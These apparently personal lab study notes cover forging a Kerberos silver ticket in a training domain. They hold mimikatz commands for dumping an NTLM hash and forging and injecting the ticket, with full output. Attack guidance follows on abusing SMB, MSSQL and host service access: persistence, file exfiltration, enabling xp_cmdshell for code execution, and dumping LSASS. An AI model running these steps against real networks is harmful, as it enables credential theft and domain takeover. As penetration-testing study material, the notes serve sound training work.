
Once you get an NTLM hash of service
```
mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::logonpasswords

Authentication Id : 0 ; 1147751 (00000000:00118367)
Session           : Service from 0
User Name         : iis_service
Domain            : CORP
Logon Server      : DC1
Logon Time        : 9/14/2022 4:52:14 AM
SID               : S-1-5-21-1987370270-658905905-1781884369-1109
        msv :
         [00000003] Primary
         * Username : iis_service
         * Domain   : CORP
         * NTLM     : 4d28cf5252d39971419580a51484ca09
         * SHA1     : ad321732afe417ebbd24d5c098f986c07872f312
         * DPAPI    : 1210259a27882fac52cf7c679ecf4443
...
```


##### Get SID
```
PS C:\Users\jeff> whoami /user

USER INFORMATION
----------------

User Name SID
========= =============================================
corp\jeff S-1-5-21-1987370270-658905905-1781884369-1105
```


#### Forge Ticket

```
kerberos::golden /sid:S-1-5-21-1987370270-658905905-1781884369 /domain:corp.com /ptt /target:web04.corp.com /service:http /rc4:4d28cf5252d39971419580a51484ca09 /user:jeffadmin
```

```
mimikatz # kerberos::golden /sid:S-1-5-21-1987370270-658905905-1781884369 /domain:corp.com /ptt /target:web04.corp.com /service:http /rc4:4d28cf5252d39971419580a51484ca09 /user:jeffadmin
User      : jeffadmin
Domain    : corp.com (CORP)
SID       : S-1-5-21-1987370270-658905905-1781884369
User Id   : 500
Groups Id : *513 512 520 518 519
ServiceKey: 4d28cf5252d39971419580a51484ca09 - rc4_hmac_nt
Service   : http
Target    : web04.corp.com
Lifetime  : 9/14/2022 4:37:32 AM ; 9/11/2032 4:37:32 AM ; 9/11/2032 4:37:32 AM
-> Ticket : ** Pass The Ticket **

 * PAC generated
 * PAC signed
 * EncTicketPart generated
 * EncTicketPart encrypted
 * KrbCred generated

Golden ticket for 'jeffadmin @ corp.com' successfully submitted for current session

mimikatz # exit
Bye!
```


This means we should have the ticket ready to use in memory. We can confirm this with **klist**.

```
PS C:\Tools> klist

Current LogonId is 0:0xa04cc

Cached Tickets: (1)

#0>     Client: jeffadmin @ corp.com
        Server: http/web04.corp.com @ corp.com
        KerbTicket Encryption Type: RSADSI RC4-HMAC(NT)
        Ticket Flags 0x40a00000 -> forwardable renewable pre_authent
        Start Time: 9/14/2022 4:37:32 (local)
        End Time:   9/11/2032 4:37:32 (local)
        Renew Time: 9/11/2032 4:37:32 (local)
        Session Key Type: RSADSI RC4-HMAC(NT)
        Cache Flags: 0
        Kdc Called:
```

Let's verify our access using the same command as before.

```
PS C:\Tools> iwr -UseDefaultCredentials http://web04

StatusCode        : 200
StatusDescription : OK
Content           : <!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN"
                    "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
                    <html xmlns="http://www.w3.org/1999/xhtml">
                    <head>
                    <meta http-equiv="Content-Type" cont...
RawContent        : HTTP/1.1 200 OK
                    Persistent-Auth: true
                    Accept-Ranges: bytes
                    Content-Length: 703
                    Content-Type: text/html
                    Date: Wed, 14 Sep 2022 11:37:39 GMT
                    ETag: "b752f823fc8d81:0"
                    Last-Modified: Wed, 14 Sep 20...
Forms             :
Headers           : {[Persistent-Auth, true], [Accept-Ranges, bytes], [Content-Length, 703], [Content-Type,
                    text/html]...}
Images            : {}
InputFields       : {}
Links             : {@{outerHTML=<a href="http://go.microsoft.com/fwlink/?linkid=66138&amp;clcid=0x409"><img
                    src="iisstart.png" alt="IIS" width="960" height="600" /></a>; tagName=A;
                    href=http://go.microsoft.com/fwlink/?linkid=66138&amp;clcid=0x409}}
ParsedHtml        :
RawContentLength  : 703
```

> Listing 29 - Accessing the SMB share with the silver ticket


| SPN Type           | What You Might Get                                                |
| ------------------ | ----------------------------------------------------------------- |
| `cifs/server`      | Access to file shares (\server\share), write shells, copy secrets |
| `http/webapp`      | Admin panel access, webshell upload, app secrets, data            |
| `mssqlsvc/sql01`   | Full SQL access, `xp_cmdshell`, lateral movement                  |
| `host/server`      | RDP/WMI/WinRM access, LSASS dumping, persistence                  |
| `ldap/dc01` (rare) | Domain enumeration via LDAP                                       |
| `wsman/server`     | Remote PowerShell (WinRM) as the impersonated user                |
| `rpcss/server`     | COM/DCOM execution if RPC is enabled                              |

### 📂 Target: SMB Share (`cifs/web01`)

If you forge a ticket for `cifs/web01`:

powershell

CopyEdit

`net use \\web01\c$ /user:corp\jeffadmin`

- 🧠 Browse the file system as `jeffadmin`
    
- 💣 Drop persistence (DLLs, scheduled tasks, startup folders)
    
- 🔍 Exfil files (config files, database backups, web.config, connection strings)
    
- 🧬 Plant tools for further pivoting (e.g., RDPWrap, Rubeus, Beacon loaders)
    

---

### 🧠 Target: MSSQL (`mssqlsvc/web01`)

Forge a ticket like:

bash

CopyEdit

`Rubeus tgtenc /user:jeffadmin ... /service:mssqlsvc /target:web01`

Then:

powershell

CopyEdit

`sqlcmd -S web01 -E`

- 🧾 Log in as `jeffadmin`
    
- 🎯 Run SQL commands:
    
    - Add users
        
    - Enable xp_cmdshell → RCE on the server
        
    - Extract credentials, customer data, tokens, etc.
        
- 🔄 Pivot into lateral movement via linked servers
    

---

### 💻 Target: HOST SPN (`host/web01`, `wsman/web01`, `termsrv/web01`)

Used for: **WMI, WinRM, RDP, SMB**

- If `jeffadmin` is in **Administrators** group:
    
    - ✅ WinRM / RDP access
        
    - 🎯 Full interactive access
        
    - 📦 Can dump LSASS → escalate to domain compromise



``
```
iwr -UseDefaultCredentials http://web04
```

